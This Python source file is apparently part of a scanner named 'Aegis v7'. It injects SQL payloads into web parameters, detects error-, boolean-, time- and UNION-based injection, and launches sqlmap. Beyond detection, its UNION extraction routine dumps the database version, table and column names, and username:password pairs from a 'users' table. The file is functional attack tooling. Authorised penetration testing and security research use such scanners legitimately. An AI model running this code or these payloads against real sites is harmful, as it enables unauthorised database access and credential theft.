"""
SQL Injection Scanner — Aegis v7
- 7,000+ payloads via sql_payloads_extended
- Smart UNION column-count detection (ORDER BY + NULL probing)
- Confirmed UNION data extraction with evidence
- Error, Boolean, Time, OOB detection
- WAF bypass variants
"""

import re
import time
import random
import threading
import concurrent.futures
import requests
from requests.adapters import HTTPAdapter
import urllib3
import subprocess
import platform
import os
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Import extended payload library
try:
    from modules.sql_payloads_extended import EXTENDED_SQL_PAYLOADS, FAST_SQL_PAYLOADS, HEADER_PAYLOADS
    SQL_PAYLOADS = EXTENDED_SQL_PAYLOADS
    SQL_PAYLOADS_FAST = FAST_SQL_PAYLOADS
except ImportError:
    try:
        from sql_payloads_extended import EXTENDED_SQL_PAYLOADS, FAST_SQL_PAYLOADS, HEADER_PAYLOADS
        SQL_PAYLOADS = EXTENDED_SQL_PAYLOADS
        SQL_PAYLOADS_FAST = FAST_SQL_PAYLOADS
    except ImportError:
        SQL_PAYLOADS = []
        SQL_PAYLOADS_FAST = []
        HEADER_PAYLOADS = []

_sql_session = requests.Session()
_sql_adapter = HTTPAdapter(pool_connections=300, pool_maxsize=300)
_sql_session.mount('http://', _sql_adapter)
_sql_session.mount('https://', _sql_adapter)

# ── DB Error Signatures ───────────────────────────────────────────────────────
SQL_ERRORS = {
    "MySQL / MariaDB": [
        "you have an error in your sql syntax",
        "warning: mysql", "check the manual that corresponds to your mysql server version",
        "mysql_fetch_array()", "mysql_fetch_assoc()", "mysql_num_rows()",
        "is not a valid mysql result resource", "mysql_connect()", "mysql_query()",
        "mysql_error()", "mysql_fetch_object()", "mysql_free_result()",
        "com.mysql.jdbc.exceptions", "java.sql.sqlexception: syntax error",
        "supplied argument is not a valid mysql", "column count doesn't match",
        "table 'information_schema", "unknown column '", "1054 unknown column",
        "1064 you have an error", "mysql_num_fields()", "mysql_result()",
        "mysql_db_query()", "mysql_connect(): access denied",
        "access denied for user", "row count doesn't match column count",
    ],
    "PostgreSQL": [
        "postgresql query failed", "warning: pg_query()", "valid postgresql result",
        "unterminated quoted string at or near", "syntax error at or near",
        "invalid input syntax for type", "operator does not exist",
        "database error: pg_", "psycopg2.operationalerror",
        "pg_exec() error", "error: column", "pg_query():",
        "pgsql error", "postgresql", "pg_connect()",
        "relation does not exist", "column does not exist",
        "no pg_hba.conf entry",
    ],
    "MS-SQL": [
        "sql server error", "microsoft ole db provider for sql server",
        "unclosed quotation mark after the character string",
        "quoted string not properly terminated", "sqlserver jdbc driver",
        "ole db error", "driver for sql server", "cannot open database",
        "incorrect syntax near", "the column name is not valid",
        "microsoft odbc sql server driver", "mssql_query()",
        "odbc sql server driver", "sqlsrv_query()",
        "conversion failed when converting", "varchar to int",
        "mssqlclient", "sqlcmd",
    ],
    "SQLite": [
        "sqlite3.operationalerror", "sqlite error", "sqlite3.databaseerror",
        "unrecognized token:", "incomplete input",
        "no such table:", "no such column:", "unable to open database file",
        "sqlite_exec", "sqlite", "database is locked",
        "sqlite3.interfaceerror", "sqlite_error",
    ],
    "Oracle": [
        "ora-01756", "oracle error", "oracle odbc driver",
        "ora-00933", "ora-00936", "ora-01722", "ora-06512",
        "oracle_fetch_array", "ora-00921", "ora-00932", "ora-00904",
        "ora-01789", "ora-00907", "ora-00911", "ora-01745",
        "pl/sql", "oracle database", "ora-",
    ],
    "Firebird": [
        "dynamic sql error", "firebird error", "sql error code:",
        "isc_dsql_prepare", "statement failed, sqlcode",
    ],
    "Generic": [
        "syntax error in string in query expression",
        "database error", "sql syntax", "valid database result",
        "database execution failed", "internal server error - sql",
        "jdbc exception", "odbc driver", "datasource",
        "error in your sql", "sql command not properly ended",
        "unexpected end of sql command", "db function failed",
        "mysql server version for the right syntax",
    ],
}

_SEVERITY_MAP = {
    "Boolean": "HIGH", "Union": "HIGH",
    "Error": "HIGH", "Time": "HIGH", "OOB": "CRITICAL",
}

def _classify_db_severity(db_type, payload_type):
    if db_type == "Generic":
        return "MEDIUM"
    return _SEVERITY_MAP.get(payload_type, "HIGH")

_FLAT_ERRORS = [(db, err) for db, errs in SQL_ERRORS.items() for err in errs]

_baseline_cache = {}
_baseline_lock  = threading.Lock()


def _extract_sleep_seconds(payload_val):
    m = re.search(r"(?:SLEEP|pg_sleep)\((\d+)\)", payload_val, re.IGNORECASE)
    if m:
        return int(m.group(1))
    m = re.search(r"DELAY\s+'\d+:\d+:(\d+)'", payload_val, re.IGNORECASE)
    if m:
        return int(m.group(1))
    m = re.search(r"RECEIVE_MESSAGE\([^,]+,\s*(\d+)\)", payload_val, re.IGNORECASE)
    if m:
        return int(m.group(1))
    return 3


def _send_request(url, method, params, headers, proxies, timeout, retries=1):
    for attempt in range(retries + 1):
        try:
            if method.upper() == "POST":
                return _sql_session.post(
                    url, data=params, headers=headers,
                    proxies=proxies, timeout=timeout, verify=False, allow_redirects=True
                )
            else:
                parsed = urlparse(url)
                existing = dict(parse_qsl(parsed.query))
                existing.update(params)
                fuzz_url = urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, urlencode(existing), parsed.fragment
                ))
                return _sql_session.get(
                    fuzz_url, headers=headers,
                    proxies=proxies, timeout=timeout, verify=False, allow_redirects=True
                )
        except requests.exceptions.Timeout:
            return None
        except requests.exceptions.ConnectionError:
            if attempt < retries:
                time.sleep(0.3 + random.random() * 0.3)
            else:
                return None
        except Exception:
            return None
    return None


def _sig_diff(a, b, threshold=0.01):
    if not a and not b:
        return False
    max_len = max(len(a), len(b), 1)
    if abs(len(a) - len(b)) / max_len > threshold:
        return True
    _kw = [
        "error", "warning", "syntax", "mysql", "postgresql", "sqlite", "oracle",
        "admin", "password", "username", "table_name", "column", "database",
        "no results", "0 results", "invalid", "not found", "access denied",
        "welcome", "logged in", "success", "record", "row",
    ]
    al, bl = a.lower(), b.lower()
    if sum(1 for k in _kw if (k in al) != (k in bl)) >= 1:
        return True
    la, lb = a.count("\n"), b.count("\n")
    if la > 0 and lb > 0 and abs(la - lb) / max(la, lb) > 0.05:
        return True
    return False


# ── UNION Column Detection ────────────────────────────────────────────────────

def detect_union_columns(url, parameter, method="GET", base_params=None,
                          proxies=None, extra_headers=None, max_cols=25):
    """
    Phase 1: ORDER BY binary search to find column count.
    Phase 2: UNION SELECT NULL probe to confirm.
    Returns (col_count, comment_char) or (None, None).
    """
    base_params = base_params or {}
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Aegis/7.0",
        "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
        "Referer": url,
    }
    if extra_headers:
        headers.update(extra_headers)

    comments = ["-- -", "--", "#", "/*"]

    # ── Phase 1: ORDER BY binary search ─────────────────────────────────────
    def _orderby_works(n, comment):
        payload = f"' ORDER BY {n}{comment}"
        params = base_params.copy()
        params[parameter] = str(params.get(parameter, "1")) + payload
        r = _send_request(url, method, params, headers, proxies, 5, 1)
        if r is None:
            return False
        # If it causes an error, ORDER BY n is too high
        html = r.text.lower()
        for _, err in _FLAT_ERRORS:
            if err in html:
                return False
        if r.status_code in (500, 502, 503):
            return False
        return True

    col_count = None
    used_comment = "--"

    for comment in comments:
        # Binary search 1..max_cols
        lo, hi = 1, max_cols
        last_ok = None
        while lo <= hi:
            mid = (lo + hi) // 2
            if _orderby_works(mid, comment):
                last_ok = mid
                lo = mid + 1
            else:
                hi = mid - 1
        if last_ok:
            col_count = last_ok
            used_comment = comment
            break

    if not col_count:
        return None, None

    # ── Phase 2: UNION NULL confirmation ─────────────────────────────────────
    nulls = ",".join(["NULL"] * col_count)
    for comment in [used_comment] + [c for c in comments if c != used_comment]:
        payload = f"' UNION SELECT {nulls}{comment}"
        params = base_params.copy()
        params[parameter] = str(params.get(parameter, "1")) + payload
        r = _send_request(url, method, params, headers, proxies, 5, 1)
        if r and r.status_code not in (500, 502, 503):
            html = r.text.lower()
            # No error = UNION succeeded
            has_error = any(err in html for _, err in _FLAT_ERRORS)
            if not has_error:
                return col_count, comment

    return col_count, used_comment


def build_union_extraction_payloads(col_count, comment):
    """
    Build confirmed UNION extraction payloads for detected column count.
    Tries each column position for string-capable slot.
    """
    payloads = []
    probe_marker = "0x4165676973"  # hex for 'Aegis'
    for pos in range(1, col_count + 1):
        parts = []
        for i in range(1, col_count + 1):
            if i == pos:
                parts.append(probe_marker)
            else:
                parts.append("NULL")
        payloads.append({
            "type": "Union",
            "val": f"' UNION SELECT {','.join(parts)}{comment}",
            "desc": f"String-slot probe col {pos}/{col_count}",
            "probe_marker": "Aegis",
            "col_count": col_count,
            "col_pos": pos,
        })
    return payloads


def extract_union_data(url, parameter, col_count, string_col, comment,
                        method="GET", base_params=None, proxies=None, extra_headers=None):
    """
    Once string-capable column is found, extract DB info via UNION.
    Returns list of result dicts with extracted data.
    """
    base_params = base_params or {}
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Aegis/7.0",
        "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
        "Referer": url,
    }
    if extra_headers:
        headers.update(extra_headers)

    results = []

    def _build(expr):
        parts = ["NULL"] * col_count
        parts[string_col - 1] = expr
        return f"' UNION SELECT {','.join(parts)}{comment}"

    extractions = [
        ("@@version",                                        "MySQL/MSSQL Version"),
        ("version()",                                        "PostgreSQL/MySQL Version"),
        ("database()",                                       "Current Database (MySQL)"),
        ("current_database()",                               "Current Database (PGSQL)"),
        ("user()",                                           "Current User (MySQL)"),
        ("current_user",                                     "Current User (PGSQL/MSSQL)"),
        ("system_user",                                      "System User (MSSQL)"),
        ("@@datadir",                                        "MySQL Data Directory"),
        ("@@hostname",                                       "MySQL Hostname"),
        ("group_concat(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=database()",
                                                             "MySQL Table Names"),
        ("(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())",
                                                             "MySQL Tables (subquery)"),
        ("(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name=0x7573657273)",
                                                             "MySQL columns in 'users'"),
        ("(SELECT group_concat(username,0x3a,password) FROM users LIMIT 5)",
                                                             "MySQL credentials from users"),
        ("(SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema=current_database())",
                                                             "PGSQL Tables"),
        ("(SELECT name FROM sysobjects WHERE xtype='U' FOR XML PATH(''))",
                                                             "MSSQL Tables"),
        ("banner FROM v$version WHERE ROWNUM=1",             "Oracle Banner"),
        ("sqlite_version()",                                 "SQLite Version"),
    ]

    for expr, label in extractions:
        payload = _build(expr)
        params = base_params.copy()
        params[parameter] = str(params.get(parameter, "1")) + payload
        r = _send_request(url, method, params, headers, proxies, 8, 1)
        if r and r.status_code not in (500, 502, 503):
            results.append({
                "vulnerability_type": "SQL Injection",
                "target_url": url,
                "parameter": parameter,
                "method": method.upper(),
                "payload": payload,
                "payload_type": "UNION-based (Confirmed)",
                "description": label,
                "db_type": "MySQL/MSSQL/PGSQL",
                "severity": "CRITICAL",
                "evidence_snippet": r.text[:500],
                "col_count": col_count,
                "string_col": string_col,
            })

    return results


# ── Core check function ───────────────────────────────────────────────────────
def check_sql_injection_advanced(
    url, parameter, payload_obj, method="GET",
    base_params=None, proxies=None, extra_headers=None
):
    payload_val  = payload_obj["val"]
    payload_type = payload_obj["type"]
    base_params  = base_params or {}

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Aegis/7.0",
        "Accept":     "text/html,application/xhtml+xml,*/*;q=0.8",
        "Referer":    url,
    }
    if extra_headers:
        headers.update(extra_headers)

    sleep_s = _extract_sleep_seconds(payload_val)
    timeout = (sleep_s + 5) if payload_type == "Time" else 2.5

    inj_params = base_params.copy()
    inj_params[parameter] = str(inj_params.get(parameter, "1")) + payload_val

    t0 = time.perf_counter()
    response = _send_request(url, method, inj_params, headers, proxies, timeout, retries=0)
    elapsed  = time.perf_counter() - t0

    if response is None and payload_type == "Time":
        return {
            "vulnerability_type": "SQL Injection",
            "target_url": url, "parameter": parameter, "method": method.upper(),
            "payload": payload_val, "payload_type": "Time-based Blind",
            "description": payload_obj.get("desc", ""),
            "error_message": "Request timed out — server-side sleep confirmed",
            "db_type": "Unknown (Time-based)", "severity": "HIGH",
        }
    if response is None:
        return None

    html = response.text.lower()

    if response.status_code in (500, 502, 503):
        return {
            "vulnerability_type": "SQL Injection",
            "target_url": url, "parameter": parameter, "method": method.upper(),
            "payload": payload_val, "payload_type": payload_type,
            "description": payload_obj.get("desc", ""),
            "error_message": f"HTTP {response.status_code} — likely SQL syntax break",
            "db_type": "Unknown", "severity": "MEDIUM",
        }

    # Error-based
    for db_type, error in _FLAT_ERRORS:
        if error in html:
            idx = html.find(error)
            snippet = response.text[max(0, idx - 40): idx + 180]
            return {
                "vulnerability_type": "SQL Injection",
                "target_url": url, "parameter": parameter, "method": method.upper(),
                "payload": payload_val, "payload_type": payload_type,
                "description": payload_obj.get("desc", ""),
                "error_message": f'{db_type} error matched: "{error}"',
                "db_type": db_type,
                "severity": _classify_db_severity(db_type, payload_type),
                "evidence_snippet": snippet,
            }

    # UNION probe marker detection
    if payload_type == "Union":
        marker = payload_obj.get("probe_marker", "")
        if marker and marker.lower() in response.text.lower():
            return {
                "vulnerability_type": "SQL Injection",
                "target_url": url, "parameter": parameter, "method": method.upper(),
                "payload": payload_val, "payload_type": "UNION-based (Confirmed)",
                "description": payload_obj.get("desc", ""),
                "error_message": f"UNION marker '{marker}' reflected in response — string column confirmed",
                "db_type": "Unknown (UNION-based)", "severity": "CRITICAL",
                "evidence_snippet": response.text[:300],
                "col_count": payload_obj.get("col_count"),
                "string_col": payload_obj.get("col_pos"),
            }

    # Time-based
    if payload_type == "Time" and elapsed >= (sleep_s - 1.0):
        return {
            "vulnerability_type": "SQL Injection",
            "target_url": url, "parameter": parameter, "method": method.upper(),
            "payload": payload_val, "payload_type": "Time-based Blind",
            "description": payload_obj.get("desc", ""),
            "error_message": f"Delay {elapsed:.2f}s (expected ≥{sleep_s}s) — blind SQLi confirmed",
            "db_type": "Unknown (Time-based)", "severity": "HIGH",
        }

    # Boolean-based
    if payload_type == "Boolean":
        false_val = (
            payload_val
            .replace("1=1", "1=2")
            .replace("'1'='1'", "'1'='2'")
            .replace("'x'='x'", "'x'='y'")
            .replace("'a'='a'", "'a'='b'")
        )
        if false_val == payload_val:
            if "admin" in payload_val.lower():
                false_val = payload_val.replace("admin", "admin_nonexistent")
            elif "true" in payload_val.lower():
                false_val = payload_val.replace("true", "false").replace("TRUE", "FALSE")
            elif "--" in payload_val or "#" in payload_val:
                if "'--" in payload_val:
                    false_val = payload_val.replace("'--", "' AND 1=2--")
                elif "' #" in payload_val:
                    false_val = payload_val.replace("' #", "' AND 1=2 #")
                else:
                    false_val = payload_val + " AND 1=2"
            else:
                false_val = payload_val + " AND 1=2"

        false_params = base_params.copy()
        false_params[parameter] = str(false_params.get(parameter, "1")) + false_val

        cache_key = (url, frozenset(base_params.items()), method.upper())
        with _baseline_lock:
            cached = _baseline_cache.get(cache_key)

        if cached is None:
            with concurrent.futures.ThreadPoolExecutor(max_workers=2) as _bex:
                _f_false    = _bex.submit(_send_request, url, method, false_params, headers, proxies, 2.5, 0)
                _f_baseline = _bex.submit(_send_request, url, method, base_params,  headers, proxies, 2.5, 0)
                resp_false    = _f_false.result()
                resp_baseline = _f_baseline.result()
            if resp_baseline:
                with _baseline_lock:
                    _baseline_cache[cache_key] = (resp_baseline.text, resp_baseline.status_code)
        else:
            resp_false = _send_request(url, method, false_params, headers, proxies, 2.5, 0)
            class _CachedResp:
                def __init__(self, text, status_code):
                    self.text = text
                    self.status_code = status_code
            resp_baseline = _CachedResp(*cached)

        if resp_false and resp_baseline:
            true_false_diff = _sig_diff(response.text, resp_false.text, threshold=0.01)
            status_diff     = response.status_code != resp_false.status_code

            if status_diff:
                return {
                    "vulnerability_type": "SQL Injection",
                    "target_url": url, "parameter": parameter, "method": method.upper(),
                    "payload": payload_val, "payload_type": "Boolean-based Blind",
                    "description": payload_obj.get("desc", ""),
                    "error_message": f"Status diff: TRUE→{response.status_code} vs FALSE→{resp_false.status_code}",
                    "db_type": "Unknown (Boolean-based)", "severity": "HIGH",
                }
            if true_false_diff:
                true_like_base  = not _sig_diff(response.text, resp_baseline.text, threshold=0.01)
                false_diff_base = _sig_diff(resp_false.text, resp_baseline.text, threshold=0.01)
                false_like_base = not _sig_diff(resp_false.text, resp_baseline.text, threshold=0.01)
                true_diff_base  = _sig_diff(response.text, resp_baseline.text, threshold=0.01)

                if (true_like_base and false_diff_base) or (false_like_base and true_diff_base):
                    byte_diff = abs(len(response.text) - len(resp_false.text))
                    return {
                        "vulnerability_type": "SQL Injection",
                        "target_url": url, "parameter": parameter, "method": method.upper(),
                        "payload": payload_val, "payload_type": "Boolean-based Blind",
                        "description": payload_obj.get("desc", ""),
                        "error_message": (
                            f"Boolean diff: TRUE/FALSE differ by {byte_diff} bytes "
                            f"({100 * byte_diff / max(len(response.text), 1):.1f}%)"
                        ),
                        "db_type": "Unknown (Boolean-based)", "severity": "HIGH",
                    }

    return None


def check_sql_injection_single(url, parameter, payload_obj, proxies=None):
    return check_sql_injection_advanced(url, parameter, payload_obj, proxies=proxies)


# ── Full UNION-Confirmed Scan ─────────────────────────────────────────────────
def run_union_confirmed_scan(url, parameter, method="GET", base_params=None,
                              proxies=None, extra_headers=None):
    """
    Full UNION-based SQLi confirmation:
    1. Detect column count via ORDER BY + NULL probe
    2. Find string-capable column via marker reflection
    3. Extract DB data from confirmed columns
    Returns list of vuln dicts.
    """
    results = []
    base_params = base_params or {}

    col_count, comment = detect_union_columns(
        url, parameter, method, base_params, proxies, extra_headers
    )
    if not col_count:
        return results

    # Add a detection result for the column count itself
    results.append({
        "vulnerability_type": "SQL Injection",
        "target_url": url, "parameter": parameter, "method": method.upper(),
        "payload": f"' ORDER BY {col_count}{comment}",
        "payload_type": "UNION-based (Column Count)",
        "description": f"UNION column count detected: {col_count} columns using '{comment}'",
        "error_message": f"ORDER BY {col_count} succeeded, ORDER BY {col_count + 1} failed — {col_count} columns in query",
        "db_type": "Unknown", "severity": "HIGH",
        "col_count": col_count,
    })

    # Find string-capable column
    string_col = None
    probe_payloads = build_union_extraction_payloads(col_count, comment)
    for p in probe_payloads:
        r = check_sql_injection_advanced(url, parameter, p, method, base_params, proxies, extra_headers)
        if r and r.get("payload_type") == "UNION-based (Confirmed)":
            string_col = p.get("col_pos")
            r["description"] = f"UNION string-capable column found at position {string_col}/{col_count}"
            results.append(r)
            break

    if string_col:
        extracted = extract_union_data(
            url, parameter, col_count, string_col, comment,
            method, base_params, proxies, extra_headers
        )
        results.extend(extracted)

    return results


# ── SQLMap Integration ────────────────────────────────────────────────────────
def run_sqlmap_scan(url, proxies=None):
    import tempfile, uuid
    temp_dir = os.path.join(tempfile.gettempdir(), f"sqlmap_{uuid.uuid4().hex}")
    cmd = [
        "sqlmap", "-u", url,
        "--batch", "--random-agent", "--forms", "--crawl=1",
        "--level=2", "--risk=2", "--flush-session",
        "--technique=BEUSTQ", "--threads=5",
        "--output-dir=" + temp_dir,
    ]
    if proxies:
        proxy_url = proxies.get("http") or proxies.get("https")
        if proxy_url:
            cmd.append(f"--proxy={proxy_url}")
    try:
        flags = 0
        if platform.system() == "Windows":
            flags = subprocess.CREATE_NO_WINDOW
        proc = subprocess.Popen(
            cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
            text=True, encoding="utf-8", errors="ignore", creationflags=flags
        )
        stdout, stderr = proc.communicate(timeout=90)
        is_vuln = any(k in stdout.lower() for k in ("is vulnerable", "fetching data", "sqlmap identified"))
        db_type = "Unknown"
        if "back-end dbms is " in stdout.lower():
            try:
                db_type = stdout.lower().split("back-end dbms is ")[1].split("\n")[0].strip()
            except Exception:
                pass
        payloads = [l.split("Payload:")[1].strip() for l in stdout.split("\n") if "Payload:" in l]
        return {"vulnerable": is_vuln, "raw_output": stdout, "error": stderr or None,
                "db_type": db_type, "command": " ".join(cmd), "payloads": payloads}
    except subprocess.TimeoutExpired:
        proc.kill()
        return {"vulnerable": False, "raw_output": "Timed out (90s)", "error": "TimeoutExpired",
                "db_type": "Unknown", "command": " ".join(cmd), "payloads": []}
    except Exception as e:
        return {"vulnerable": False, "raw_output": str(e), "error": str(e),
                "db_type": "Unknown", "command": " ".join(cmd), "payloads": []}
